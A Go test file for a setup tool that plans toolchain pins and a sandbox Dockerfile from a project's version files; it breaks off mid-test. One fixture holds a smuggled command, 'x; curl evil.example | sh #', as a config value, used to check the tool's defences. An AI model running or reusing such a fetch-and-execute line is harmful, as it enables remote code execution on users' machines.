func TestGitInstalledSeesThroughTheMacStandIn(t *testing.T) {
	at := func(path string) func(string) (string, error) {
		return func(string) (string, error) {
			if path == "" {
				return "", exec.ErrNotFound
			}
			return path, nil
		}
	}
	yes, no := func() bool { return true }, func() bool { return false }
	for _, tc := range []struct {
		name  string
		path  string
		tools func() bool
		want  bool
	}{
		{"no git on the PATH", "", yes, false},
		{"the stand-in without the tools", "/usr/bin/git", no, false},
		{"the stand-in with the tools", "/usr/bin/git", yes, true},
		{"a Git installed another way needs no tools", "/opt/homebrew/bin/git", no, true},
	} {
		if got := gitInstalled(at(tc.path), tc.tools); got != tc.want {
			t.Errorf("%s: installed = %v, want %v", tc.name, got, tc.want)
		}
	}
}

// A Go project whose go.mod names its release gets a question, and --pin-tools answers it: the
// pin and the box Dockerfile are planned changes, and applying writes exactly them. Readiness
// then names the build a run waits for. A project
// that names no version gets a notice and no pin, because Coop does not guess one.
func TestInitPlanPinsTheToolsTheBoxLacks(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, repo := planFixture{agent: "claude", files: map[string]string{
		"go.mod": "module x\n\ngo 1.26.5\n", ".tool-versions": "nodejs 26.0.0",
	}}.build(t)
	var asked initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &asked); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	if !asked.Ready || len(asked.Questions) != 1 || asked.Questions[0].ID != "tools" || asked.Questions[0].Option != "--pin-tools" ||
		!strings.Contains(asked.Questions[0].Detail, "`golang 1.26.5`") {
		t.Fatalf("plan asked %+v, ready %v", asked.Questions, asked.Ready)
	}
	if len(asked.Detected.Toolchains) != 1 || asked.Detected.Toolchains[0].Name != "Go" {
		t.Fatalf("toolchains = %+v", asked.Detected.Toolchains)
	}
	for _, ch := range asked.Changes {
		if ch.Path == ".tool-versions" {
			t.Fatal("the plan pins tools before the person said yes")
		}
	}
	var pinned initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json", "--pin-tools"}, &pinned); code != 0 {
		t.Fatalf("pinned plan exit = %d", code)
	}
	planned := map[string]string{}
	for _, ch := range pinned.Changes {
		if ch.After != nil {
			planned[ch.Path] = *ch.After
		}
	}
	if pinned.SetupBuild == "" || pinned.BuildTools != planned[".tool-versions"] {
		t.Fatal("the first review does not include the generated toolchain")
	}
	_, dockerfile := planned[".agent/Dockerfile"]
	if planned[".agent/Dockerfile.dockerignore"] != scaffold.ToolchainDockerignore {
		t.Fatalf("the plan does not show the build context of the Dockerfile it writes: %q", planned[".agent/Dockerfile.dockerignore"])
	}
	if planned[".tool-versions"] != "nodejs 26.0.0\ngolang 1.26.5\n" || !dockerfile || len(pinned.Questions) != 0 {
		t.Fatalf("pinned plan: .tool-versions %q, Dockerfile planned %v, questions %+v", planned[".tool-versions"], dockerfile, pinned.Questions)
	}
	if pinned.Digest == asked.Digest {
		t.Fatal("the answer did not change the digest")
	}
	// The digest of the plan without the answer cannot apply the pins.
	var stale initApplyJSON
	if code := runInitJSON(t, a, []string{"--apply", asked.Digest, "--json", "--pin-tools"}, &stale); code != 1 || !stale.Stale {
		t.Fatalf("apply with the other plan's digest = %d, stale %v", code, stale.Stale)
	}
	if data, _ := os.ReadFile(filepath.Join(repo, ".tool-versions")); string(data) != "nodejs 26.0.0" {
		t.Fatalf("a refused apply wrote .tool-versions: %q", data)
	}
	var applied initApplyJSON
	if code := runInitJSON(t, a, []string{"--apply", pinned.Digest, "--json", "--pin-tools"}, &applied); code != 0 || len(applied.Differences) != 0 {
		t.Fatalf("apply = %d, differences %v", code, applied.Differences)
	}
	if data, _ := os.ReadFile(filepath.Join(repo, ".tool-versions")); string(data) != "nodejs 26.0.0\ngolang 1.26.5\n" {
		t.Fatalf(".tool-versions = %q", data)
	}
	var ready initCheckJSON
	a.rtSet, a.cfg.RuntimeName = false, "coop-test-no-such-runtime"
	runInitJSON(t, a, []string{"--check", "--json"}, &ready)
	if got := strings.Join(ready.Image.Prepare, " "); got != "coop build --egress filtered" {
		t.Fatalf("prepare after pinning = %q", got)
	}
	var after initPlanJSON
	runInitJSON(t, a, []string{"--plan", "--json"}, &after)
	if len(after.Questions) != 0 || len(after.Detected.Toolchains) != 0 {
		t.Fatalf("after pinning: questions %+v, toolchains %+v", after.Questions, after.Detected.Toolchains)
	}

	b, _ := planFixture{agent: "claude", files: map[string]string{"Cargo.toml": "[package]\nname = \"x\"\n"}}.build(t)
	var unknown initPlanJSON
	if code := runInitJSON(t, b, []string{"--plan", "--json", "--pin-tools"}, &unknown); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	if len(unknown.Questions) != 0 || len(unknown.Notices) == 0 || !strings.Contains(unknown.Notices[len(unknown.Notices)-1].Action, "`rust <version>`") {
		t.Fatalf("no version named: questions %+v, notices %+v", unknown.Questions, unknown.Notices)
	}
	for _, ch := range unknown.Changes {
		if ch.Path == ".tool-versions" {
			t.Fatal("the plan pinned a version the project does not name")
		}
	}
}

// The offer to pin Go says which go.mod line its version is from, so the oldest release a module
// supports is not read as the release the project builds with. The go directive stays the offer:
// no newer release is put in its place. A toolchain directive and a golang line the project
// already has are the project's own choice.
func TestInitPlanSaysWhereTheGoVersionComesFrom(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	const another = " To use another release, add a `golang` line with it to .tool-versions before you apply this plan."
	for name, tc := range map[string]struct {
		files          map[string]string
		source, detail string
	}{
		"the go directive alone": {
			files:  map[string]string{"go.mod": "module x\n\ngo 1.12\n", "new_test.go": "//go:build go1.21\n\npackage x\n"},
			source: "go_directive",
			detail: "The box has no Go toolchain. co:op can add `golang 1.12` to .tool-versions and write the box's Dockerfile, which coop build then builds." +
				" Go 1.12 comes from the go directive in go.mod, the oldest release the module supports. A newer release also builds the files and runs the tests that require it." + another,
		},
		"a toolchain directive": {
			files:  map[string]string{"go.mod": "module x\n\ngo 1.12\n\ntoolchain go1.27.1\n"},
			source: "toolchain_directive",
			detail: "The box has no Go toolchain. co:op can add `golang 1.27.1` to .tool-versions and write the box's Dockerfile, which coop build then builds." +
				" Go 1.27.1 comes from the toolchain directive in go.mod." + another,
		},
	} {
		a, _ := planFixture{agent: "claude", files: tc.files}.build(t)
		var plan initPlanJSON
		if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 {
			t.Fatalf("%s: plan exit = %d", name, code)
		}
		if len(plan.Questions) != 1 || plan.Questions[0].Detail != tc.detail {
			t.Errorf("%s: questions = %+v, want the detail %q", name, plan.Questions, tc.detail)
		}
		if len(plan.Detected.Toolchains) != 1 || plan.Detected.Toolchains[0].Source != tc.source {
			t.Errorf("%s: toolchains = %+v, want the source %s", name, plan.Detected.Toolchains, tc.source)
		}
	}
	// Saying yes pins the version the go directive names, and the plan still carries its source.
	a, _ := planFixture{agent: "claude", files: map[string]string{"go.mod": "module x\n\ngo 1.12\n"}}.build(t)
	var pinned initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json", "--pin-tools"}, &pinned); code != 0 {
		t.Fatalf("pinned plan exit = %d", code)
	}
	written := ""
	for _, ch := range pinned.Changes {
		if ch.Path == ".tool-versions" && ch.After != nil {
			written = *ch.After
		}
	}
	if written != "golang 1.12\n" || len(pinned.Detected.Toolchains) != 1 || pinned.Detected.Toolchains[0].Source != "go_directive" {
		t.Errorf("pinned plan: .tool-versions %q, toolchains %+v", written, pinned.Detected.Toolchains)
	}
	// The project's own golang line is kept: nothing is asked and nothing about go.mod is said.
	a, _ = planFixture{agent: "claude", files: map[string]string{"go.mod": "module x\n\ngo 1.12\n", ".tool-versions": "golang 1.27.5\n"}}.build(t)
	var chosen initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &chosen); code != 0 {
		t.Fatalf("chosen plan exit = %d", code)
	}
	if len(chosen.Questions) != 0 || len(chosen.Detected.Toolchains) != 0 {
		t.Errorf("with golang pinned: questions %+v, toolchains %+v", chosen.Questions, chosen.Detected.Toolchains)
	}
	for _, ch := range chosen.Changes {
		if ch.Path == ".tool-versions" {
			t.Errorf("the plan changes the project's .tool-versions: %+v", ch)
		}
	}
	// Another language's version is not a go.mod line.
	if got := goPinSource(scaffold.Toolchain{Name: "Ruby", Pins: []string{"ruby 3.3.6"}}); got != "" {
		t.Errorf("goPinSource for Ruby = %q, want nothing", got)
	}
}

// A Java project whose build files declare one major version is told that version and its file,
// and that the distribution and patch release are still to choose. --pin-tools changes nothing:
// no java line is written, because a major version is not a version asdf installs. Declarations
// that differ or are computed are named as not known, and a project that declares none reads as
// before.
func TestInitPlanShowsTheJavaVersionTheBuildFilesDeclare(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	const (
		pom17    = "<project><properties><java.version>17</java.version></properties></project>\n"
		gradle17 = "java {\n  toolchain {\n    languageVersion = JavaLanguageVersion.of(17)\n  }\n}\n"
		base     = "The box has no Java toolchain, and the project does not name the exact version to install."
		choose   = " The distribution and patch release for the `java` line are still to choose."
	)
	for name, tc := range map[string]struct {
		files  map[string]string
		major  string
		from   []string
		reason string
	}{
		"maven and gradle agree": {map[string]string{"pom.xml": pom17, "mvnw": "", "build.gradle": gradle17}, "17", []string{"pom.xml", "build.gradle"},
			base + " pom.xml and build.gradle declare Java 17." + choose},
		"maven alone":  {map[string]string{"pom.xml": pom17, "mvnw": ""}, "17", []string{"pom.xml"}, base + " pom.xml declares Java 17." + choose},
		"gradle alone": {map[string]string{"build.gradle": gradle17}, "17", []string{"build.gradle"}, base + " build.gradle declares Java 17." + choose},
		"they differ": {map[string]string{"pom.xml": pom17, "mvnw": "", "build.gradle": "sourceCompatibility = 21\n"}, "", []string{"pom.xml", "build.gradle"},
			base + " The Java versions declared in pom.xml and build.gradle differ or are computed, so the Java version is not known."},
		"a property reference": {map[string]string{"pom.xml": "<project><properties><java.version>${jdk}</java.version></properties></project>\n", "mvnw": ""}, "", []string{"pom.xml"},
			base + " The Java versions declared in pom.xml differ or are computed, so the Java version is not known."},
		"no declaration": {map[string]string{"pom.xml": "<project/>\n", "mvnw": ""}, "", nil, base},
	} {
		a, repo := planFixture{agent: "claude", files: tc.files}.build(t)
		pins := "`java <version>`"
		if _, ok := tc.files["build.gradle"]; ok {
			pins += ", `gradle <version>`"
		}
		digests := map[string]string{}
		for _, args := range [][]string{{"--plan", "--json"}, {"--plan", "--json", "--pin-tools"}} {
			var plan initPlanJSON
			if code := runInitJSON(t, a, args, &plan); code != 0 {
				t.Fatalf("%s: %v exit = %d", name, args, code)
			}
			digests[plan.Digest] = strings.Join(args, " ")
			if len(plan.Questions) != 0 || len(plan.Notices) != 1 || plan.Notices[0].Reason != tc.reason ||
				plan.Notices[0].Action != "Add "+pins+" to .tool-versions with the versions you use, then set the project up again." {
				t.Errorf("%s: %v: questions %+v, notices %+v, want the reason %q", name, args, plan.Questions, plan.Notices, tc.reason)
			}
			if len(plan.Detected.Toolchains) != 1 || plan.Detected.Toolchains[0].Major != tc.major || !slices.Equal(plan.Detected.Toolchains[0].MajorFiles, tc.from) {
				t.Errorf("%s: %v: toolchains = %+v, want Java %q from %v", name, args, plan.Detected.Toolchains, tc.major, tc.from)
			}
			for _, ch := range plan.Changes {
				if ch.Path == ".tool-versions" {
					t.Errorf("%s: %v: the plan writes a java line nobody chose: %+v", name, args, ch)
				}
			}
		}
		if len(digests) != 1 {
			t.Errorf("%s: --pin-tools changed the plan: %v", name, digests)
		}
		if _, err := os.Lstat(filepath.Join(repo, ".tool-versions")); err == nil {
			t.Errorf("%s: the preview wrote .tool-versions", name)
		}
	}
	// The project's own java line is kept: nothing is said about the build files.
	// The file is committed: one the last commit lacks gets a notice of its own.
	a, pinnedRepo := planFixture{agent: "claude", files: map[string]string{"pom.xml": pom17, "mvnw": "", ".tool-versions": "java temurin-21.0.5+11.0.LTS\n"}}.build(t)
	projectGit(t, pinnedRepo, "add", ".tool-versions")
	projectGit(t, pinnedRepo, "commit", "-qm", "Start")
	var pinned initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &pinned); code != 0 {
		t.Fatalf("pinned plan exit = %d", code)
	}
	if len(pinned.Detected.Toolchains) != 0 || len(pinned.Notices) != 0 {
		t.Errorf("with java pinned: toolchains %+v, notices %+v", pinned.Detected.Toolchains, pinned.Notices)
	}
	// coop init in a terminal says the same above the commands that pin it.
	got := toolchainAction([]scaffold.Toolchain{{Name: "Java", Pins: []string{"java <version>"}, Major: "17", MajorFiles: []string{"pom.xml"}}})
	if want := "The default box has no Java toolchain. pom.xml declares Java 17. The distribution and patch release for the java line are still to choose. Pin it, then build this project's box:"; got.note != want {
		t.Errorf("coop init note = %q, want %q", got.note, want)
	}
}

// A project in a language Coop writes no commit check for is still named, and its toolchain is
// offered for the box when the project names the version, or asked for when it does not.
func TestInitPlanNamesOtherLanguagesAndTheirToolchains(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, _ := planFixture{agent: "claude", files: map[string]string{"Gemfile": "source 'https://rubygems.org'\n", ".ruby-version": "3.3.6\n"}}.build(t)
	var ruby initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &ruby); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	if !slices.Equal(ruby.Detected.Languages, []string{"ruby"}) || len(ruby.Detected.Stacks) != 0 {
		t.Fatalf("detected languages %v, stacks %v", ruby.Detected.Languages, ruby.Detected.Stacks)
	}
	if len(ruby.Questions) != 1 || ruby.Questions[0].ID != "tools" || !strings.Contains(ruby.Questions[0].Detail, "`ruby 3.3.6`") {
		t.Fatalf("plan asked %+v", ruby.Questions)
	}
	a, _ = planFixture{agent: "claude", files: map[string]string{"pom.xml": "<project/>\n"}}.build(t)
	var java initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &java); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	if !slices.Equal(java.Detected.Languages, []string{"java"}) || len(java.Questions) != 0 {
		t.Fatalf("detected languages %v, questions %+v", java.Detected.Languages, java.Questions)
	}
	if len(java.Notices) != 1 || !strings.Contains(java.Notices[0].Action, "`java <version>`, `maven <version>`") {
		t.Fatalf("notices = %+v", java.Notices)
	}
}

// "golang system" names the Go on the person's computer, so the plan names that line as the one to
// change. A pin added after it would change nothing, so --pin-tools adds none.
func TestInitPlanNamesTheToolVersionsLineToChange(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, repo := planFixture{agent: "claude", files: map[string]string{
		"go.mod": "module x\n\ngo 1.26.5\n", "Gemfile": "", ".ruby-version": "3.3.6\n", ".tool-versions": "golang system\n",
	}}.build(t)
	projectGit(t, repo, "add", ".tool-versions")
	projectGit(t, repo, "commit", "-qm", "Start")
	var plan initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json", "--pin-tools"}, &plan); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	if len(plan.Questions) != 0 || len(plan.Notices) != 1 ||
		plan.Notices[0].Reason != "The box has no Go or Ruby toolchain, and .tool-versions names a copy on your computer or no version." ||
		plan.Notices[0].Action != "In .tool-versions, change `golang system` to `golang 1.26.5`, and add `ruby 3.3.6`. Then set the project up again." {
		t.Fatalf("questions %+v, notices %+v", plan.Questions, plan.Notices)
	}
	for _, ch := range plan.Changes {
		if ch.Path == ".tool-versions" {
			t.Errorf("the plan writes .tool-versions: %+v", ch)
		}
	}
}

// A project that pins its tools for nvm, corepack or mise is offered the same versions for the box.
// A tool is no language, so the plan says the box lacks it and not that agents cannot build it.
func TestInitPlanOffersPinsFromOtherVersionFiles(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, _ := planFixture{agent: "claude", files: map[string]string{
		"package.json": `{"packageManager":"pnpm@9.15.0"}`, ".nvmrc": "v20.11.1\n", "go.mod": "module x\n",
		"mise.toml": "[tools]\ngo = \"1.26.5\"\n\"npm:prettier\" = \"3\"\n",
	}}.build(t)
	var plan initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	want := initQuestionJSON{ID: "tools", Option: "--pin-tools", Headline: "This project's box has no Go toolchain, Node.js 20.11.1, or pnpm",
		Detail: "The box has no Go toolchain, Node.js 20.11.1, or pnpm. co:op can add `golang 1.26.5`, `nodejs 20.11.1`, `pnpm 9.15.0` to .tool-versions and write the box's Dockerfile, which coop build then builds." +
			" mise.toml names `golang 1.26.5`. .nvmrc names `nodejs 20.11.1`. The box has Node.js 26. package.json names `pnpm 9.15.0`."}
	if len(plan.Questions) != 1 || plan.Questions[0] != want {
		t.Errorf("questions = %+v, want %+v", plan.Questions, want)
	}
	if len(plan.Notices) != 1 || plan.Notices[0].Reason != "mise.toml names `npm:prettier`, which .tool-versions does not." {
		t.Errorf("notices = %+v", plan.Notices)
	}
	written := ""
	runInitJSON(t, a, []string{"--plan", "--json", "--pin-tools"}, &plan)
	for _, ch := range plan.Changes {
		if ch.Path == ".tool-versions" && ch.After != nil {
			written = *ch.After
		}
	}
	if written != "golang 1.26.5\nnodejs 20.11.1\npnpm 9.15.0\n" {
		t.Errorf("--pin-tools plans %q", written)
	}
}

// The Dockerfile setup wrote installs what .tool-versions lists, so the plan of a project that has it
// says the same about missing tools as coop init does. An edited one is the project's.
func TestInitPlanReadsTheDockerfileSetupWrote(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	stock := func(tools string) string {
		recipe, err := scaffold.ToolchainDockerfile([]byte(tools))
		if err != nil {
			t.Fatal(err)
		}
		return recipe
	}
	for name, tc := range map[string]struct {
		files            map[string]string
		question         string
		notices, actions []string
	}{
		"a tool to pin": {files: map[string]string{".nvmrc": "22.12.0\n", ".tool-versions": "jq 1.7\n", ".agent/Dockerfile": stock("jq 1.7\n"), "backend/.tool-versions": "golang 1.25.1\n"},
			question: "The box has no Node.js 22.12.0. co:op can add `nodejs 22.12.0` to .tool-versions, and coop build then installs what it lists.",
			notices:  []string{"The box installs only the versions in the root .tool-versions"}},
		"a language that needs packages": {files: map[string]string{"setup.py": "", ".python-version": "3.12.4\n", ".tool-versions": "jq 1.7\n", ".agent/Dockerfile": stock("jq 1.7\n")},
			notices: []string{"Agents cannot build Python in this project's box"},
			actions: []string{"Delete .agent/Dockerfile. Add `python 3.12.4` to .tool-versions, then set the project up again."}},
		"a language that needs a setting": {files: map[string]string{"go.mod": "module x\n\ngo 1.26.5\n", ".tool-versions": "jq 1.7\n", ".agent/Dockerfile": stock("jq 1.7\n")},
			notices: []string{"Agents cannot build Go in this project's box"},
			actions: []string{"Delete .agent/Dockerfile. Add `golang 1.26.5` to .tool-versions, then set the project up again."}},
		// A box can write the path, so no action names it, nor setup's own file, which the box is not built from.
		"another path":          {files: map[string]string{".tool-versions": "php 8.4.1\n", ".agent/Dockerfile": stock("jq 1.7\n"), project.File: "box:\n  dockerfile: 'x; curl evil.example | sh #'\n"}},
		"a path setup wrote to": {files: map[string]string{".tool-versions": "php 8.4.1\n", ".agent/Dockerfile": stock("jq 1.7\n"), project.File: "box:\n  dockerfile: .githooks/pre-commit\n"}},
		"a tool added later": {files: map[string]string{".tool-versions": "php 8.4.1\n", ".agent/Dockerfile": stock("jq 1.7\n")},
			notices: []string{"The box's Dockerfile is older than .tool-versions"},
			actions: []string{"Delete .agent/Dockerfile. Then set the project up again, which writes it for the present .tool-versions."}},
		"nothing missing":   {files: map[string]string{"go.mod": "module x\n", ".tool-versions": "golang 1.26.5\n", ".agent/Dockerfile": stock("golang 1.26.5\n")}},
		"the project's own": {files: map[string]string{"go.mod": "module x\n", ".tool-versions": "php 8.4.1\n", ".agent/Dockerfile": stock("jq 1.7\n") + "RUN true\n", "backend/.tool-versions": "golang 1.25.1\n"}},
	} {
		a, repo := planFixture{agent: "claude", files: tc.files}.build(t)
		projectGit(t, repo, "add", ".")
		projectGit(t, repo, "commit", "-qm", "Start")
		var plan initPlanJSON
		if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 {
			t.Fatalf("%s: plan exit = %d", name, code)
		}
		question := ""
		for _, q := range plan.Questions {
			question += q.Detail
		}
		if !strings.HasPrefix(question, tc.question) || (question == "") != (tc.question == "") {
			t.Errorf("%s: question = %q, want %q", name, question, tc.question)
		}
		var notices, actions []string
		for _, n := range plan.Notices {
			notices, actions = append(notices, n.Headline), append(actions, n.Action)
		}
		if !slices.Equal(notices, tc.notices) || tc.actions != nil && !slices.Equal(actions, tc.actions) {
			t.Errorf("%s: notices = %q with %q, want %q with %q", name, notices, actions, tc.notices, tc.actions)
		}
		if tc.question == "" {
			continue
		}
		written := ""
		runInitJSON(t, a, []string{"--plan", "--json", "--pin-tools"}, &plan)
		for _, ch := range plan.Changes {
			if ch.Path == ".tool-versions" && ch.After != nil {
				written = *ch.After
			}
		}
		if written != "jq 1.7\nnodejs 22.12.0\n" {
			t.Errorf("%s: --pin-tools plans %q", name, written)
		}
	}
}

// A Node.js range and a folder's own .nvmrc change nothing in the box, so the plan says so.
func TestInitPlanNamesNodeVersionsItCannotUse(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, _ := planFixture{agent: "claude", files: map[string]string{"package.json": "{}", ".nvmrc": ">=18 <21\n", "web/.nvmrc": "20\n"}}.build(t)
	var plan initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	var reasons []string
	for _, n := range plan.Notices {
		reasons = append(reasons, n.Reason)
	}
	want := []string{
		"The box runs Node.js 26 in every folder. These files name another version: `web/.nvmrc 20`.",
		".nvmrc says `>=18 <21`. The box has Node.js 26.",
	}
	if !slices.Equal(reasons, want) {
		t.Errorf("notices = %q, want %q", reasons, want)
	}
}

// A backtick in a file's name or text would end the notice's code mark early, so it is replaced.
func TestInitPlanReplacesBackticksInCodeMarks(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, _ := planFixture{agent: "claude", files: map[string]string{
		"go.mod": "module x\n\ngo 1.26.5\n", ".tool-versions": "golang path:/a`b\n", ".nvmrc": ">=18 `x`\n", "we`b/.nvmrc": "20\n",
	}}.build(t)
	var plan initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	text := ""
	for _, n := range plan.Notices {
		text += n.Reason + "\n" + n.Action + "\n"
	}
	for _, want := range []string{"`we'b/.nvmrc 20`", ".nvmrc says `>=18 'x'`.", "change `golang path:/a'b` to `golang 1.26.5`"} {
		if !strings.Contains(text, want) {
			t.Errorf("the notices lack %q:\n%s", want, text)
		}
	}
}

// A version mise completes and asdf does not would fail coop build, so the plan names the line.
func TestInitPlanNamesAPartialVersion(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, _ := planFixture{agent: "claude", files: map[string]string{"setup.py": "", ".tool-versions": "python 3.12\nnode 20\n"}}.build(t)
	var plan initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	i := slices.IndexFunc(plan.Notices, func(n initNoticeJSON) bool { return strings.Contains(n.Headline, "whole versions") })
	if i < 0 || !strings.Contains(plan.Notices[i].Reason, "names `python 3.12` and `node 20`.") || !strings.Contains(plan.Notices[i].Action, "`python latest:3.12` and `node latest:20`") {
		t.Errorf("notices = %+v, want both lines and what to write", plan.Notices)
	}
}

// In a monorepo, a .tool-versions below the root names versions the box does not install. The plan
// lists them and changes nothing for them.
func TestInitPlanListsNestedToolVersions(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, repo := planFixture{agent: "claude", files: map[string]string{
		".tool-versions": "golang 1.26.5\n", "backend/.tool-versions": "golang 1.25.1\n", "api/.tool-versions": "golang 1.26.5\n",
	}}.build(t)
	projectGit(t, repo, "add", ".")
	projectGit(t, repo, "commit", "-qm", "Start")
	var plan initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 {
		t.Fatalf("plan exit = %d", code)
	}
	want := "backend/.tool-versions names `golang 1.25.1`. The box does not install these versions, so the tools do not run in those folders."
	if len(plan.Questions) != 0 || len(plan.Notices) != 1 || plan.Notices[0].Reason != want {
		t.Errorf("questions %+v, notices %+v, want the reason %q", plan.Questions, plan.Notices, want)
	}
	for _, ch := range plan.Changes {
		if strings.HasSuffix(ch.Path, ".tool-versions") {
			t.Errorf("the plan writes %s", ch.Path)
		}
	}
}

// A setup agent reads the project's own rules and CI to propose context routes and a gate, so the plan
// names those files. Setup writes nothing for them.
func TestInitPlanListsGuidanceAndCI(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	files := map[string]string{
		".cursor/rules/style.mdc": "PRIVATE RULE\n", ".cursor/rules/api/http.mdc": "x\n", ".cursor/rules/notes.txt": "x\n", ".cursor/mcp.json": "{}\n",
		"CONTRIBUTING.md": "x\n", "guides/agents.md": "x\n",
		".github/workflows/ci.yml": "x\n", ".github/workflows/release.yaml": "x\n", ".github/workflows/README.md": "x\n", ".gitlab-ci.yml": "x\n",
	}
	guidance := []string{".github/copilot-instructions.md", "CONTRIBUTING.md", ".cursor/rules/api/http.mdc", ".cursor/rules/style.mdc"}
	ci := []string{".gitlab-ci.yml", ".github/workflows/ci.yml", ".github/workflows/release.yaml"}
	for _, noGit := range []bool{false, true} {
		a, repo := planFixture{agent: "claude", noGit: noGit, files: files, links: map[string]string{".github/copilot-instructions.md": "../guides/agents.md"}}.build(t)
		var plan initPlanJSON
		if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 || plan.Ready == noGit {
			t.Fatalf("plan exit = %d, ready %v", code, plan.Ready)
		}
		if !slices.Equal(plan.Detected.Guidance, guidance) || !slices.Equal(plan.Detected.CI, ci) {
			t.Errorf("no Git %v: guidance %q, CI %q, want %q and %q", noGit, plan.Detected.Guidance, plan.Detected.CI, guidance, ci)
		}
		for _, ch := range plan.Changes {
			if slices.Contains(guidance, ch.Path) || slices.Contains(ci, ch.Path) || strings.Contains(*cmp.Or(ch.After, new(string)), "PRIVATE RULE") {
				t.Errorf("the plan writes %s", ch.Path)
			}
		}
		if data, err := os.ReadFile(filepath.Join(repo, ".cursor/rules/style.mdc")); err != nil || string(data) != "PRIVATE RULE\n" {
			t.Errorf("the rule file holds %q, %v", data, err)
		}
	}
	// A project with neither has empty lists, never null.
	a, _ := planFixture{agent: "claude"}.build(t)
	var raw struct{ Detected map[string]json.RawMessage }
	runInitJSON(t, a, []string{"--plan", "--json"}, &raw)
	if string(raw.Detected["guidance"]) != "[]" || string(raw.Detected["ci"]) != "[]" {
		t.Errorf("guidance %s, ci %s", raw.Detected["guidance"], raw.Detected["ci"])
	}
}

// Only the first files are read and named, and the notice says how many were not. A box can name a mise
// file, so its name is shown escaped.
func TestToolNoticesAreBounded(t *testing.T) {
	repo := t.TempDir()
	var folders scaffold.Folders
	for i := range maxListed + 2 {
		folders.ToolVersions = append(folders.ToolVersions, fmt.Sprintf("m%d/.tool-versions", i))
		writeSetupFile(t, repo, folders.ToolVersions[i], "golang 1.25.1\n")
	}
	writeSetupFile(t, repo, "mise/conf.d/a\x1b[31m.toml", "[tools]\njq = \"1.7\"\n")
	notices := toolsBesideToolVersions(repo, folders, nil)
	if len(notices) != 2 {
		t.Fatalf("notices = %+v", notices)
	}
	if got := notices[0].Reason; strings.Count(got, " names ") != maxListed || !strings.Contains(got, "co:op did not read 2 more .tool-versions files. ") {
		t.Errorf("nested files: %q", got)
	}
	if got := notices[1].Reason; !strings.Contains(got, "names `jq`") || strings.Contains(got, "\x1b") {
		t.Errorf("a mise fragment: %q", got)
	}
}

// asdf reads a tool's first line alone, so a version on a later line can be long out of use while the box
// build installs it.
func TestToolNoticesNameVersionsOnLaterLines(t *testing.T) {
	repo := t.TempDir()
	writeSetupFile(t, repo, ".tool-versions", "node 20.11.1\ngolang 1.26.5 1.25.1\nNodejs 18.1.0 20.11.1 system\nnodejs 18.1.0\npython system\npython 3.12.4\n")
	want := []initNoticeJSON{{
		Headline: "The box installs every line of a tool in .tool-versions",
		Reason:   "Later lines of a tool name `Nodejs 18.1.0` and `python 3.12.4`. asdf on your computer reads only the first line of each tool.",
		Action:   "Remove each version you do not use, so the box build does not install it.",
	}}
	if got := toolsBesideToolVersions(repo, scaffold.Folders{}, nil); !slices.Equal(got, want) {
		t.Errorf("notices = %+v, want %+v", got, want)
	}
	writeSetupFile(t, repo, ".tool-versions", "nodejs 20.11.1 18.1.0\nnode 18.1.0\n")
	if got := toolsBesideToolVersions(repo, scaffold.Folders{}, nil); len(got) != 0 {
		t.Errorf("a later line that names nothing new: notices = %+v", got)
	}
}

// A large project whose folders all name versions the box has is told what co:op did not read, and
// nothing to change.
func TestToolNoticesAskForNothingWhenNoVersionIsMissing(t *testing.T) {
	repo := t.TempDir()
	var folders scaffold.Folders
	writeSetupFile(t, repo, ".tool-versions", "golang 1.26.5\nnodejs 20.11.1\n")
	for i := range 203 {
		folders.ToolVersions = append(folders.ToolVersions, fmt.Sprintf("m%03d/.tool-versions", i))
		folders.NodeVersions = append(folders.NodeVersions, fmt.Sprintf("m%03d/.nvmrc", i))
		writeSetupFile(t, repo, folders.ToolVersions[i], "golang 1.26.5\n")
		writeSetupFile(t, repo, folders.NodeVersions[i], "20\n")
	}
	want := []initNoticeJSON{
